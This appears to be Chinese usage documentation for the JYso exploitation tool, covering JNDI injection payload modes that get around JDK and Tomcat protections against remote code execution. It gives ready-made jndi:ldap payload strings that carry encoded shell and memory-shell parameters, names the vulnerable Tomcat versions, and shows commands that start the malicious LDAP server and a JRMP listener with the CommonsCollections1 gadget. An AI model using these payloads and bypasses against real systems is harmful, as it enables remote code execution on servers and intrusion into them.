JNDI injection payload 的**Gadget与Payload不区分大小写**。

```
对于 JNDI injection payload 是这一处的说明 ----+ 
                                              |
jndi:ldap://127.0.0.1:1389/TomcatBypass <-----+  /M-EX-MS-TSMSFromJMXS/shell/LXB3IDEyMzQ1Ng==
```

# Basic

引用远程类加载方式打入。

Oracle JDK 11.0.1, 8u191, 7u201, and 6u211及以后的版本，为了限制LDAP协议的JNDI利用，将系统属性com.sun.jndi.ldap.object.trustURLCodebase的默认值设置为false，即默认不允许LDAP从远程地址加载objectfactory类。

# TomcatBypass

本地工厂类加载方式打入

9.0.63后forceString选项已作为安全强化措施删除。
tomcat-embed-core || tomcat-catalina <= 9.0.62 （Spring Boot Starter Tomcat <= 2.6.7）可用。

# Deserialization

通过反序列化触发 gadget。

# GroovyBypass

通过 groovy.lang.GroovyShell 来构造命令执行。

# WebsphereBypass

通过 com.ibm.ws.client.applicationclient.ClientJ2CCFFactory 构造类加载。

# TomcatJdbc

可选factoryType
```
org.apache.tomcat.dbcp.dbcp2.BasicDataSourceFactory
org.apache.tomcat.dbcp.dbcp.BasicDataSourceFactory
org.apache.commons.dbcp2.BasicDataSourceFactory
org.apache.commons.dbcp.BasicDataSourceFactory
com.alibaba.druid.pool.DruidDataSourceFactory
org.apache.tomcat.jdbc.pool.DataSourceFactory
```

通过H2 Payload来构造JS代码执行

```示例
ldap://127.0.0.1:1389/TomcatJdbc/M-EX-MS-TFMSFromJMX-gz/org.apache.tomcat.dbcp.dbcp2.BasicDataSourceFactory/shell/[base64_params]
```

# ldap2rmi

用于trustSerialData 绕过

在JDK20+版本中com.sun.jndi.ldap.object.trustSerialData属性默认为false，无法在com.sun.jndi.ldap.Obj#decodeObject中反序列化

通过设置javaRemoteLocation来使用com.sun.jndi.ldap.Obj#decodeRmiObject还原Factory对象，从ldap转换成rmi进行绕过

需要启动两次JYso

```
java -jar JYso-[version].jar -j -i 127.0.0.1
```

```
java -cp JYso-[version].jar com.qi4l.Jyso.exploit.JRMPListener 1099 -g CommonsCollections1 -p calc
```

新版jdk中已修复

![image](https://github.com/user-attachments/assets/97d335ec-2812-4713-92a4-14ee5e5d5d83)


# onlyref

同上用于trustSerialData 绕过

自 JDK 21 开始 com.sun.jndi.ldap.object.trustSerialData 参数默认为 false, 即无法通过 LDAP 协议触发反序列化

利用本地Factory进行攻击时，可以通过设置objectClass为javaNamingReference来避免进行反序列化，利用decodeReference来还原Factory对象

新版jdk中已修复

![image](https://github.com/user-attachments/assets/51eecba3-3e3c-4dd7-b0ab-4b2cca911a94)

